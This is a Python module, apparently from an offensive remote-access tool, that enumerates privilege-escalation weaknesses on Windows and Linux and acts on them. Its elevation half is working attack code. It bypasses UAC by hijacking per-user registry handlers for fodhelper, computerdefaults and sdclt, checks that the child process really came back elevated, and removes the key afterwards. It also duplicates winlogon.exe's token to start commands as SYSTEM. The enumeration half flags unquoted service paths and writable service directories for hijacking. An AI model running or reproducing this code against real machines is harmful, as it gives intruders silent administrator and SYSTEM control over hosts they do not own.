"""Privilege enumeration and elevation.

Two halves:

* ``check()`` / ``report()`` - read-only enumeration, safe to run anywhere.
* ``elevate_uac()`` / ``steal_system_token()`` - the active part. These change
  the host, so they only ever run when the operator asks for them.

Windows elevation paths
-----------------------
``elevate_uac`` abuses auto-elevating binaries that resolve a command out of
per-user registry state: ``fodhelper.exe`` (``ms-settings``), ``computerdefaults.exe``
(``mscfile``) and ``sdclt.exe /KickOffElev`` (``App Paths\\control.exe``). The
first two read a handler under ``HKCU\\Software\\Classes`` and run it at high
integrity *without* prompting, so a user in Administrators gains a high-integrity
child with no consent dialog. This does not cross a privilege boundary for a
standard user: UAC consent cannot be bypassed, only skipped for someone who
could already consent.

Each binary reads its key through a different resolver, and vendors retire them
independently, so ``elevate_uac`` verifies rather than assumes: it fires a probe
child first and only reports success when that child actually comes back at High
integrity. A launch that "succeeded" but produced no elevated process is
reported as a failure, because that is what it is.

``steal_system_token`` duplicates ``winlogon.exe``'s token to run a command as
SYSTEM. It needs ``SeDebugPrivilege``, so it works only from an already
elevated context. It is the admin-to-SYSTEM step, not a user-to-admin step.
"""

from __future__ import annotations

import os
import platform
import subprocess
import sys
import tempfile
import threading
import time
from contextlib import suppress

PLATFORM = platform.system()

TOKEN_QUERY = 0x0008
TOKEN_ADJUST_PRIVILEGES = 0x0020
TOKEN_DUPLICATE = 0x0002
TOKEN_ASSIGN_PRIMARY = 0x0001
MAXIMUM_ALLOWED = 0x02000000
PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
SE_PRIVILEGE_ENABLED = 0x00000002
TOKEN_INTEGRITY_LEVEL = 25
TOKEN_PRIVILEGES_CLASS = 3
TOKEN_CLASS_PRIVILEGES = 3
SECURITY_IMPERSONATION = 2
TOKEN_PRIMARY = 1
LOGON_WITH_PROFILE = 0x00000001
CREATE_NEW_CONSOLE = 0x00000010

INTEGRITY_NAMES = {
    0x0000: "Untrusted",
    0x1000: "Low",
    0x2000: "Medium",
    0x2100: "Medium Plus",
    0x3000: "High",
    0x4000: "System",
    0x5000: "Protected",
}

INTERESTING_SUID = {
    "nmap", "find", "vim", "vi", "nano", "bash", "sh", "dash", "zsh",
    "python", "python2", "python3", "perl", "ruby", "node", "php",
    "tar", "cp", "mv", "rsync", "dd", "awk", "gawk", "sed", "less", "more",
    "man", "env", "tee", "su", "mount", "umount", "pkexec", "docker",
    "systemctl", "journalctl", "apt", "apt-get", "passwd", "chsh",
}

DEADLINE_SECONDS = 8.0
PROBE_TIMEOUT = 2.0

# Directories with odd ownership or reparse points. A write probe inside them
# can block indefinitely (C:\Program Files\WindowsApps does), which is not
# worth a hijack candidate.
SKIP_DIR_MARKERS = (
    "\\windowsapps\\",
    "\\windows defender\\",
    "\\$recycle.bin\\",
    "\\system volume information\\",
)


# --------------------------------------------------------------------------- #
# Win32 entry points
# --------------------------------------------------------------------------- #
_WIN = None


def _win_api():
    """Load the token APIs once, with explicit prototypes.

    Without ``argtypes`` ctypes guesses, and its guesses for these signatures
    are wrong often enough that every call fails with ERROR_INVALID_PARAMETER
    (87) and the check silently reports "unknown". Declaring them is what makes
    the results real.
    """
    global _WIN
    if _WIN is not None:
        return _WIN

    import ctypes
    from ctypes import wintypes

    class SID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Sid", ctypes.c_void_p), ("Attributes", wintypes.DWORD)]

    class TOKEN_MANDATORY_LABEL(ctypes.Structure):
        _fields_ = [("Label", SID_AND_ATTRIBUTES)]

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", wintypes.DWORD), ("HighPart", wintypes.LONG)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", wintypes.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("PrivilegeCount", wintypes.DWORD),
                    ("Privileges", LUID_AND_ATTRIBUTES * 1)]

    class STARTUPINFOW(ctypes.Structure):
        _fields_ = [
            ("cb", wintypes.DWORD), ("lpReserved", wintypes.LPWSTR),
            ("lpDesktop", wintypes.LPWSTR), ("lpTitle", wintypes.LPWSTR),
            ("dwX", wintypes.DWORD), ("dwY", wintypes.DWORD),
            ("dwXSize", wintypes.DWORD), ("dwYSize", wintypes.DWORD),
            ("dwXCountChars", wintypes.DWORD), ("dwYCountChars", wintypes.DWORD),
            ("dwFillAttribute", wintypes.DWORD), ("dwFlags", wintypes.DWORD),
            ("wShowWindow", wintypes.WORD), ("cbReserved2", wintypes.WORD),
            ("lpReserved2", ctypes.c_void_p), ("hStdInput", wintypes.HANDLE),
            ("hStdOutput", wintypes.HANDLE), ("hStdError", wintypes.HANDLE),
        ]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [
            ("hProcess", wintypes.HANDLE), ("hThread", wintypes.HANDLE),
            ("dwProcessId", wintypes.DWORD), ("dwThreadId", wintypes.DWORD),
        ]

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)

    kernel32.GetCurrentProcess.argtypes = []
    kernel32.GetCurrentProcess.restype = wintypes.HANDLE
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.CloseHandle.restype = wintypes.BOOL
    kernel32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
    kernel32.OpenProcess.restype = wintypes.HANDLE

    advapi32.OpenProcessToken.argtypes = [wintypes.HANDLE, wintypes.DWORD,
                                          ctypes.POINTER(wintypes.HANDLE)]
    advapi32.OpenProcessToken.restype = wintypes.BOOL
    advapi32.GetTokenInformation.argtypes = [wintypes.HANDLE, ctypes.c_int,
                                             ctypes.c_void_p, wintypes.DWORD,
                                             ctypes.POINTER(wintypes.DWORD)]
    advapi32.GetTokenInformation.restype = wintypes.BOOL
    advapi32.GetSidSubAuthorityCount.argtypes = [ctypes.c_void_p]
    advapi32.GetSidSubAuthorityCount.restype = ctypes.POINTER(ctypes.c_ubyte)
    advapi32.GetSidSubAuthority.argtypes = [ctypes.c_void_p, wintypes.DWORD]
    advapi32.GetSidSubAuthority.restype = ctypes.POINTER(wintypes.DWORD)
    advapi32.LookupPrivilegeNameW.argtypes = [wintypes.LPCWSTR,
                                              ctypes.POINTER(LUID),
                                              wintypes.LPWSTR,
                                              ctypes.POINTER(wintypes.DWORD)]
    advapi32.LookupPrivilegeNameW.restype = wintypes.BOOL
    advapi32.LookupPrivilegeValueW.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR,
                                               ctypes.POINTER(LUID)]
    advapi32.LookupPrivilegeValueW.restype = wintypes.BOOL
    advapi32.AdjustTokenPrivileges.argtypes = [wintypes.HANDLE, wintypes.BOOL,
                                               ctypes.c_void_p, wintypes.DWORD,
                                               ctypes.c_void_p, ctypes.c_void_p]
    advapi32.AdjustTokenPrivileges.restype = wintypes.BOOL
    advapi32.DuplicateTokenEx.argtypes = [wintypes.HANDLE, wintypes.DWORD,
                                          ctypes.c_void_p, ctypes.c_int,
                                          ctypes.c_int,
                                          ctypes.POINTER(wintypes.HANDLE)]
    advapi32.DuplicateTokenEx.restype = wintypes.BOOL
    advapi32.CreateProcessWithTokenW.argtypes = [
        wintypes.HANDLE, wintypes.DWORD, wintypes.LPCWSTR, wintypes.LPWSTR,
        wintypes.DWORD, ctypes.c_void_p, wintypes.LPCWSTR, ctypes.c_void_p,
        ctypes.c_void_p,
    ]
    advapi32.CreateProcessWithTokenW.restype = wintypes.BOOL

    _WIN = {
        "ctypes": ctypes, "wintypes": wintypes,
        "kernel32": kernel32, "advapi32": advapi32,
        "SID_AND_ATTRIBUTES": SID_AND_ATTRIBUTES,
        "TOKEN_MANDATORY_LABEL": TOKEN_MANDATORY_LABEL,
        "LUID": LUID, "LUID_AND_ATTRIBUTES": LUID_AND_ATTRIBUTES,
        "TOKEN_PRIVILEGES": TOKEN_PRIVILEGES,
        "STARTUPINFOW": STARTUPINFOW, "PROCESS_INFORMATION": PROCESS_INFORMATION,
    }
    return _WIN


def _open_token(access=TOKEN_QUERY):
    api = _win_api()
    ctypes, wintypes = api["ctypes"], api["wintypes"]
    token = wintypes.HANDLE()
    if not api["advapi32"].OpenProcessToken(api["kernel32"].GetCurrentProcess(),
                                            access, ctypes.byref(token)):
        raise OSError(ctypes.get_last_error(), "OpenProcessToken failed")
    return token


def _query_token(token, klass):
    """Return a buffer holding the TOKEN_INFORMATION_CLASS data, or None."""
    api = _win_api()
    ctypes, wintypes, advapi32 = api["ctypes"], api["wintypes"], api["advapi32"]
    size = wintypes.DWORD(0)
    advapi32.GetTokenInformation(token, klass, None, 0, ctypes.byref(size))
    if not size.value:
        return None
    buffer = ctypes.create_string_buffer(size.value)
    if not advapi32.GetTokenInformation(token, klass, buffer, size,
                                        ctypes.byref(size)):
        return None
    return buffer


# --------------------------------------------------------------------------- #
# Identity
# --------------------------------------------------------------------------- #
def is_admin() -> bool:
    if os.name == "nt":
        try:
            import ctypes

            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:  # noqa: BLE001
            return False
    return hasattr(os, "geteuid") and os.geteuid() == 0


def current_user() -> str:
    try:
        import getpass

        return getpass.getuser()
    except Exception:  # noqa: BLE001
        return "?"


def integrity_level():
    """Return (name, rid) for the current process token."""
    if os.name != "nt":
        return ("root" if is_admin() else "user", 0)

    try:
        api = _win_api()
        ctypes = api["ctypes"]
        token = _open_token()
        buffer = _query_token(token, TOKEN_INTEGRITY_LEVEL)
        if buffer is None:
            return ("unknown", 0)
        label = ctypes.cast(buffer, ctypes.POINTER(api["TOKEN_MANDATORY_LABEL"])).contents
        sid = label.Label.Sid
        count = api["advapi32"].GetSidSubAuthorityCount(sid)
        if not count:
            return ("unknown", 0)
        rid = api["advapi32"].GetSidSubAuthority(sid, count.contents.value - 1)
        if not rid:
            return ("unknown", 0)
        value = rid.contents.value
        return (INTEGRITY_NAMES.get(value, "0x%x" % value), value)
    except Exception:  # noqa: BLE001
        return ("unknown", 0)


def token_privileges():
    """Names of the privileges held by the current token."""
    if os.name != "nt":
        return []

    try:
        api = _win_api()
        ctypes, wintypes = api["ctypes"], api["wintypes"]
        token = _open_token()
        buffer = _query_token(token, TOKEN_CLASS_PRIVILEGES)
        if buffer is None:
            return []

        count = ctypes.cast(buffer, ctypes.POINTER(wintypes.DWORD)).contents.value
        # The array follows the count DWORD. Size it from the element struct:
        # TOKEN_PRIVILEGES.Privileges is a CField descriptor, not a type, and
        # ctypes.sizeof() on it raises, which silently zeroed every result.
        offset = ctypes.sizeof(wintypes.DWORD)
        stride = ctypes.sizeof(api["LUID_AND_ATTRIBUTES"])
        names = []
        for index in range(count):
            entry = api["LUID_AND_ATTRIBUTES"].from_buffer_copy(
                buffer, offset + index * stride
            )
            length = wintypes.DWORD(256)
            name = ctypes.create_unicode_buffer(256)
            if api["advapi32"].LookupPrivilegeNameW(
                None, ctypes.byref(entry.Luid), name, ctypes.byref(length)
            ):
                names.append(name.value)
        return names
    except Exception:  # noqa: BLE001
        return []


def enable_privilege(name: str) -> bool:
    """Enable a privilege in the current token (e.g. SeDebugPrivilege)."""
    if os.name != "nt":
        return False

    try:
        api = _win_api()
        ctypes, wintypes = api["ctypes"], api["wintypes"]
        token = _open_token(TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES)
        luid = api["LUID"]()
        if not api["advapi32"].LookupPrivilegeValueW(None, name, ctypes.byref(luid)):
            return False
        block = api["TOKEN_PRIVILEGES"]()
        block.PrivilegeCount = 1
        block.Privileges[0].Luid = luid
        block.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED
        ok = api["advapi32"].AdjustTokenPrivileges(
            token, False, ctypes.byref(block), 0, None, None
        )
        # AdjustTokenPrivileges reports success even when it changed nothing.
        return bool(ok) and ctypes.get_last_error() == 0
    except Exception:  # noqa: BLE001
        return False


# --------------------------------------------------------------------------- #
# Windows misconfiguration checks
# --------------------------------------------------------------------------- #
def uac_enabled() -> bool:
    if os.name != "nt":
        return False
    try:
        import winreg

        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System") as key:
            return winreg.QueryValueEx(key, "EnableLUA")[0] == 1
    except OSError:
        return True


def always_install_elevated() -> bool:
    """Both the machine and user keys must be set for the MSI trick to work."""
    if os.name != "nt":
        return False
    import winreg

    path = r"SOFTWARE\Policies\Microsoft\Windows\Installer"
    values = []
    for root in (winreg.HKEY_LOCAL_MACHINE, winreg.HKEY_CURRENT_USER):
        try:
            with winreg.OpenKey(root, path) as key:
                values.append(winreg.QueryValueEx(key, "AlwaysInstallElevated")[0] == 1)
        except OSError:
            values.append(False)
    return all(values)


_writable_cache = {}


def _local_dir(path: str):
    """Normalise to a local drive-letter directory, or None if exotic.

    Service ImagePath values use NT paths (``\\SystemRoot\\...``) and some point
    at UNC shares. Probing those over SMB blocks for the full network timeout,
    which is what made this enumeration hang for minutes.
    """
    if not path:
        return None
    expanded = os.path.expandvars(path)
    lowered = expanded.lower()
    if lowered.startswith("\\systemroot\\"):
        expanded = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"),
                                expanded[len("\\systemroot\\"):])
    elif lowered.startswith("\\??\\"):
        expanded = expanded[4:]
    try:
        expanded = os.path.normpath(expanded)
    except (OSError, ValueError):
        return None
    if len(expanded) < 2 or expanded[1] != ":":
        return None
    return expanded


def _dir_writable(path, deadline=None):
    """True if a file can be created in ``path``. Cached per directory.

    Each probe runs on a short-lived thread: some system directories make the
    create call block for minutes, and one pathological path must not stall the
    whole enumeration.
    """
    if not path:
        return False
    key = path.lower()
    if key in _writable_cache:
        return _writable_cache[key]
    if deadline is not None and time.time() >= deadline:
        return False
    if any(marker in key for marker in SKIP_DIR_MARKERS):
        _writable_cache[key] = False
        return False

    outcome = {}

    def probe():
        try:
            if os.path.isdir(path):
                handle, temp_path = tempfile.mkstemp(prefix=".ratagram-", dir=path)
                os.close(handle)
                with suppress(OSError):
                    os.unlink(temp_path)
                outcome["writable"] = True
        except OSError:
            outcome["writable"] = False

    worker = threading.Thread(target=probe, daemon=True)
    worker.start()
    worker.join(PROBE_TIMEOUT)
    # A timed-out probe counts as not writable: reporting a false negative on
    # one odd system path beats hanging an operator session.
    result = bool(outcome.get("writable"))
    _writable_cache[key] = result
    return result


def _expand(path: str) -> str:
    return os.path.expandvars(path) if path else path


def services():
    """Return (name, image_path, start_type) for every installed service."""
    if os.name != "nt":
        return []

    import winreg

    found = []
    base = r"SYSTEM\CurrentControlSet\Services"
    with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, base) as root:
        index = 0
        while True:
            try:
                name = winreg.EnumKey(root, index)
            except OSError:
                break
            index += 1
            try:
                with winreg.OpenKey(root, name) as key:
                    image = winreg.QueryValueEx(key, "ImagePath")[0]
            except OSError:
                continue
            try:
                with winreg.OpenKey(root, name) as key:
                    start = winreg.QueryValueEx(key, "Start")[0]
            except OSError:
                start = 3
            if image:
                found.append((name, _expand(image), start))
    return found


def unquoted_service_paths(budget: float = DEADLINE_SECONDS):
    """Unquoted paths that leave a writable hijack candidate.

    ``C:\\Program Files\\Vendor\\Svc\\svc.exe`` unquoted makes Windows try
    ``C:\\Program.exe``, then ``C:\\Program Files\\Vendor.exe`` and so on. If one
    of those directories is writable, dropping a binary there gets it executed
    as the service account at the next start.
    """
    hits = []
    deadline = time.time() + budget
    for name, image, start in services():
        if image.startswith('"') or not image.lower().endswith(".exe"):
            continue
        if " " not in image:
            continue
        if time.time() > deadline:
            break
        parts = image.split(" ")
        for cut in range(1, len(parts)):
            candidate = " ".join(parts[:cut]) + ".exe"
            directory = _local_dir(os.path.dirname(candidate))
            if directory:
                # The unquoted path is the misconfiguration; whether it is
                # exploitable depends on the ACL, so record that separately
                # instead of filtering the finding out.
                hits.append({
                    "service": name,
                    "image": image,
                    "hijack": candidate,
                    "directory": directory,
                    "writable": _dir_writable(directory, deadline),
                    "autostart": start in (0, 1, 2),
                })
                break
    return hits


def writable_service_binaries(budget: float = DEADLINE_SECONDS):
    """Auto-start services whose own directory is writable."""
    hits = []
    deadline = time.time() + budget
    for name, image, start in services():
        if start not in (0, 1, 2):
            continue
        exe = image.strip()
        if exe.startswith('"'):
            closing = exe.find('"', 1)
            exe = exe[1:closing] if closing > 0 else exe.strip('"')
        else:
            exe = exe.split(" ")[0]
        directory = _local_dir(os.path.dirname(exe))
        if directory is None:
            continue
        if time.time() > deadline:
            break
        if _dir_writable(directory, deadline):
            hits.append({"service": name, "image": image, "directory": directory})
    return hits


# --------------------------------------------------------------------------- #
# Windows elevation
# --------------------------------------------------------------------------- #
def _delete_tree(root, path):
    """Recursively delete a registry key; ignore absent keys."""
    import winreg

    with suppress(OSError):
        with winreg.OpenKey(root, path, 0, winreg.KEY_ALL_ACCESS) as key:
            while True:
                try:
                    child = winreg.EnumKey(key, 0)
                except OSError:
                    break
                _delete_tree(root, path + "\\" + child)
    with suppress(OSError):
        winreg.DeleteKey(root, path)


# method -> (key holding the command, subtree to remove afterwards, binary,
#            arguments for the binary, whether the key needs DelegateExecute)
#
# The three use different resolvers on purpose. ms-settings/mscfile go through
# ShellExecute class lookup; sdclt goes through the App Paths database. A build
# that hardens one does not necessarily harden the others.
UAC_HANDLERS = {
    "fodhelper": (r"Software\Classes\ms-settings\shell\open\command",
                  r"Software\Classes\ms-settings", "fodhelper.exe", None, True),
    "computerdefaults": (r"Software\Classes\mscfile\shell\open\command",
                         r"Software\Classes\mscfile", "computerdefaults.exe", None, True),
    "sdclt": (r"Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe",
              r"Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe",
              "sdclt.exe", "/KickOffElev", False),
}

UAC_PROBE_TIMEOUT = 8.0


def _system32(binary: str):
    # These live in System32, not in the Windows root, and WINDIR is absent in
    # some service and remote-execution contexts, so probe the real locations
    # instead of joining one guessed path.
    windir = os.environ.get("WINDIR") or os.environ.get("SystemRoot") or r"C:\Windows"
    return next(
        (path for path in (
            os.path.join(windir, "System32", binary),
            os.path.join(windir, "Sysnative", binary),
            os.path.join(windir, binary),
        ) if os.path.exists(path)),
        None,
    )


def _write_handler(method: str, command: str):
    import winreg

    key_path, _, _, _, delegate = UAC_HANDLERS[method]
    with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0,
                            winreg.KEY_SET_VALUE | winreg.KEY_CREATE_SUB_KEY) as key:
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, command)
        if delegate:
            # DelegateExecute is what makes the class handler be honoured
            # instead of the registered protocol/AppX handler.
            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")


def _clear_handler(method: str):
    import winreg

    _delete_tree(winreg.HKEY_CURRENT_USER, UAC_HANDLERS[method][1])


def _integrity_of(groups_text: str) -> str:
    for level in ("System", "High", "Medium", "Low"):
        if "%s Mandatory Level" % level in groups_text:
            return level.lower()
    return "unknown"


def _probe_elevation(method: str, target: str, timeout: float = UAC_PROBE_TIMEOUT):
    """Fire a throwaway child and report the integrity it really got.

    Returns (state, detail) where state is "high", "system", "medium" or
    "none". "none" means the binary ran but never executed the handler, which
    is how a hardened build behaves - the launch itself still returns success,
    which is exactly why the launch result cannot be trusted as proof.
    """
    probe = os.path.join(tempfile.gettempdir(), "ratagram_uac_%s.txt" % os.getpid())
    with suppress(OSError):
        os.remove(probe)

    _, _, binary, arguments, _ = UAC_HANDLERS[method]
    try:
        _write_handler(method, 'cmd.exe /c whoami /groups > "%s"' % probe)
    except OSError as exc:
        return "none", "could not write handler key: %s" % exc

    code = _shell_execute(target, arguments)
    if code <= 32:
        _clear_handler(method)
        return "none", "could not start %s: ShellExecute error %d" % (binary, code)

    deadline = time.monotonic() + timeout
    text = ""
    while time.monotonic() < deadline:
        if os.path.exists(probe):
            with suppress(OSError):
                with open(probe, encoding="utf-8", errors="replace") as handle:
                    text = handle.read()
            if text.strip():
                break
        time.sleep(0.2)

    _clear_handler(method)
    with suppress(OSError):
        os.remove(probe)

    state = _integrity_of(text) if text else "none"
    if state == "none":
        return "none", (
            "%s launched but never executed the handler; this build no longer "
            "honours the %s key" % (binary, method)
        )
    if state in ("high", "system"):
        return state, "%s executed the handler at %s integrity" % (binary, state)
    return state, (
        "%s executed the handler but the child stayed at %s integrity; the "
        "auto-elevate path was not applied" % (binary, state)
    )


def elevate_uac(command: str, method: str = "fodhelper", verify: bool = True,
                timeout: float = UAC_PROBE_TIMEOUT):
    """Run ``command`` at high integrity through an auto-elevating binary.

    With ``verify`` (the default) a probe child is fired first and success is
    only reported when that child really came back elevated. Set ``verify=False``
    for fire-and-forget when the caller has already proven the primitive on this
    build.

    Returns (ok, message).
    """
    if os.name != "nt":
        return False, "UAC bypass is Windows only"
    if method not in UAC_HANDLERS:
        return False, "unknown method %r (use %s)" % (method, ", ".join(UAC_HANDLERS))

    _, _, binary, arguments, _ = UAC_HANDLERS[method]
    target = _system32(binary)
    if target is None:
        return False, "%s not found in System32" % binary

    if verify:
        state, detail = _probe_elevation(method, target, timeout)
        if state not in ("high", "system"):
            return False, detail

    try:
        _write_handler(method, command)
    except OSError as exc:
        return False, "could not write handler key: %s" % exc

    code = _shell_execute(target, arguments)
    if code <= 32:
        _clear_handler(method)
        return False, "could not start %s: ShellExecute error %d" % (binary, code)

    # ShellExecuteW returns as soon as the process object exists, but the binary
    # only reads the handler once it has initialised. Deleting the key inline
    # loses that race and the handler never runs, so clean up shortly after.
    threading.Thread(target=_deferred_cleanup, args=(method,), daemon=True).start()
    suffix = " (verified elevated)" if verify else " (unverified)"
    return True, "%s launched; handler key queued for removal%s" % (binary, suffix)


def _deferred_cleanup(method, delay: float = 5.0):
    """Remove the handler once the elevated binary has had time to read it."""
    time.sleep(delay)
    _clear_handler(method)


def _hkey_current_user():
    import winreg

    return winreg.HKEY_CURRENT_USER


def _shell_execute(path, parameters=None):
    # (parameters carries the /KickOffElev argument for the sdclt method)
    """Start ``path`` through the shell so its autoElevate manifest is honoured.

    ``CreateProcess`` (what subprocess.Popen uses) refuses an auto-elevating
    binary with WinError 740, because auto-elevation is a shell behaviour, not a
    kernel one. ShellExecuteW is what applies the manifest and hands back a
    high-integrity process without a consent prompt.
    """
    import ctypes

    shell32 = ctypes.WinDLL("shell32", use_last_error=True)
    shell32.ShellExecuteW.restype = ctypes.c_void_p
    shell32.ShellExecuteW.argtypes = [
        ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_wchar_p, ctypes.c_wchar_p,
        ctypes.c_wchar_p, ctypes.c_int,
    ]
    result = shell32.ShellExecuteW(None, "open", path, parameters, None, 0)
    return int(result or 0) if result else 0


def _find_pid(image_name: str):
    result = subprocess.run(
        ["tasklist", "/FI", "IMAGENAME eq %s" % image_name, "/FO", "CSV", "/NH"],
        stdin=subprocess.DEVNULL,
        capture_output=True, text=True, timeout=60,
    )
    for line in result.stdout.splitlines():
        fields = [part.strip('"') for part in line.split('","')]
        if len(fields) >= 2 and fields[0].lower() == image_name.lower():
            with suppress(ValueError):
                return int(fields[1])
    return None


def steal_system_token(command: str, source: str = "winlogon.exe"):
    """Duplicate ``source``'s token and run ``command`` with it.

    Requires SeDebugPrivilege, i.e. an already elevated caller. This is the
    admin -> SYSTEM step.
    """
    if os.name != "nt":
        return False, "token theft is Windows only"
    if not is_admin():
        return False, "SeDebugPrivilege requires an elevated context first"

    enable_privilege("SeDebugPrivilege")

    pid = _find_pid(source)
    if pid is None:
        return False, "could not find %s" % source

    api = _win_api()
    ctypes, wintypes = api["ctypes"], api["wintypes"]
    kernel32, advapi32 = api["kernel32"], api["advapi32"]

    process = kernel32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
    if not process:
        return False, "OpenProcess(%s) failed: error %d" % (source, ctypes.get_last_error())

    token = wintypes.HANDLE()
    duplicate = wintypes.HANDLE()
    try:
        if not advapi32.OpenProcessToken(
            process, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY,
            ctypes.byref(token),
        ):
            return False, "OpenProcessToken failed: error %d" % ctypes.get_last_error()
        if not advapi32.DuplicateTokenEx(token, MAXIMUM_ALLOWED, None,
                                         SECURITY_IMPERSONATION, TOKEN_PRIMARY,
                                         ctypes.byref(duplicate)):
            return False, "DuplicateTokenEx failed: error %d" % ctypes.get_last_error()

        startup = api["STARTUPINFOW"]()
        startup.cb = ctypes.sizeof(api["STARTUPINFOW"])
        info = api["PROCESS_INFORMATION"]()
        if not advapi32.CreateProcessWithTokenW(
            duplicate, LOGON_WITH_PROFILE, None, ctypes.c_wchar_p(command),
            CREATE_NEW_CONSOLE, None, None, ctypes.byref(startup),
            ctypes.byref(info),
        ):
            return False, "CreateProcessWithTokenW failed: error %d" % ctypes.get_last_error()

        kernel32.CloseHandle(info.hThread)
        kernel32.CloseHandle(info.hProcess)
        return True, "started pid %d as SYSTEM" % info.dwProcessId
    finally:
        for handle in (duplicate, token, process):
            if handle:
                with suppress(Exception):
                    kernel32.CloseHandle(handle)


# --------------------------------------------------------------------------- #
# Linux enumeration
# --------------------------------------------------------------------------- #
def _run(cmd, timeout=30):
    try:
        result = subprocess.run(cmd, stdin=subprocess.DEVNULL,
                                capture_output=True, text=True, timeout=timeout)
        return result.stdout.strip()
    except (OSError, subprocess.SubprocessError):
        return ""


def check_linux():
    findings = []

    sudo = _run(["sudo", "-n", "-l"])
    if "NOPASSWD" in sudo:
        findings.append({"severity": "high", "title": "passwordless sudo",
                         "detail": sudo[:400]})

    suid = []
    for directory in ("/usr/bin", "/bin", "/usr/sbin", "/sbin", "/usr/local/bin"):
        if not os.path.isdir(directory):
            continue
        with suppress(OSError):
            for entry in os.listdir(directory):
                path = os.path.join(directory, entry)
                with suppress(OSError):
                    if os.path.isfile(path) and os.stat(path).st_mode & 0o4000:
                        if entry in INTERESTING_SUID:
                            suid.append(path)
    if suid:
        findings.append({"severity": "medium", "title": "SUID binaries worth reviewing",
                         "detail": ", ".join(sorted(suid)[:20])})

    caps = _run(["getcap", "-r", "/usr/bin", "/usr/sbin"])
    if caps:
        findings.append({"severity": "medium", "title": "file capabilities",
                         "detail": caps[:400]})

    try:
        import grp

        groups = {grp.getgrgid(gid).gr_name for gid in os.getgroups()}
    except Exception:  # noqa: BLE001
        groups = set()
    risky = groups & {"docker", "lxd", "disk", "adm", "shadow", "sudo", "wheel"}
    if risky:
        findings.append({"severity": "high" if risky & {"docker", "lxd", "disk"} else "low",
                         "title": "elevating group membership",
                         "detail": ", ".join(sorted(risky))})

    with suppress(OSError):
        if os.access("/etc/passwd", os.W_OK):
            findings.append({"severity": "critical", "title": "/etc/passwd is writable",
                             "detail": "add a uid-0 account"})

    findings.append({"severity": "info", "title": "kernel",
                     "detail": platform.release()})
    return findings


def check_windows():
    findings = []
    level, _rid = integrity_level()
    privileges = token_privileges()

    if not is_admin():
        findings.append({"severity": "info", "title": "not elevated",
                         "detail": "integrity %s; enumeration is still valid" % level})
    if "SeImpersonatePrivilege" in privileges:
        findings.append({"severity": "high", "title": "SeImpersonatePrivilege held",
                         "detail": "potato-style token theft is applicable"})
    if "SeDebugPrivilege" in privileges:
        findings.append({"severity": "medium", "title": "SeDebugPrivilege held",
                         "detail": "admin -> SYSTEM token theft is applicable"})
    if always_install_elevated():
        findings.append({"severity": "high", "title": "AlwaysInstallElevated enabled",
                         "detail": "any MSI runs as SYSTEM"})

    elevated = level in ("High", "System")

    for hit in unquoted_service_paths():
        access = ("directory writable from this token" if hit["writable"]
                  else "directory not writable from this token")
        findings.append({
            "severity": "high" if hit["autostart"] else "medium",
            "title": "unquoted service path",
            "detail": "%s -> %s (%s)" % (hit["service"], hit["hijack"], access),
        })

    # An elevated token can write into protected directories, so every service
    # path looks hijackable. Those results say nothing about a standard user, so
    # only run the check when it can actually indicate a boundary crossing.
    if not elevated:
        for hit in writable_service_binaries():
            findings.append({"severity": "high",
                             "title": "writable service directory",
                             "detail": "%s (%s)" % (hit["service"], hit["directory"])})

    if not uac_enabled():
        findings.append({"severity": "high", "title": "UAC disabled",
                         "detail": "every process already runs elevated"})

    if elevated:
        findings.append({"severity": "info",
                         "title": "enumerated at %s integrity" % level,
                         "detail": "writable-directory checks were skipped because "
                                   "an elevated token can write almost anywhere; "
                                   "rerun unelevated to test standard-user access"})
    return findings


def check():
    if PLATFORM == "Windows":
        findings = check_windows()
        level, _rid = integrity_level()
    else:
        findings = check_linux()
        level, _ = integrity_level()

    return {
        "platform": PLATFORM,
        "user": current_user(),
        "admin": is_admin(),
        "integrity": level,
        "privileges": token_privileges() if PLATFORM == "Windows" else [],
        "findings": findings,
    }


def report() -> str:
    data = check()
    lines = [
        "platform : %s" % data["platform"],
        "user     : %s" % data["user"],
        "admin    : %s" % data["admin"],
        "integrity: %s" % data["integrity"],
    ]
    if data["privileges"]:
        interesting = ("SeDebugPrivilege", "SeImpersonatePrivilege",
                       "SeAssignPrimaryTokenPrivilege", "SeBackupPrivilege",
                       "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege")
        wanted = [p for p in data["privileges"] if p in interesting]
        lines.append("notable  : %s" % (", ".join(wanted) or "none"))
        lines.append("privileges held: %d" % len(data["privileges"]))

    if not data["findings"]:
        lines.append("")
        lines.append("no findings")
        return "\n".join(lines)

    lines.append("")
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    for item in sorted(data["findings"], key=lambda f: order.get(f["severity"], 9)):
        lines.append("[%-8s] %s" % (item["severity"], item["title"]))
        if item.get("detail"):
            lines.append("           %s" % item["detail"])
    return "\n".join(lines)


if __name__ == "__main__":
    print(report())
    sys.exit(0)
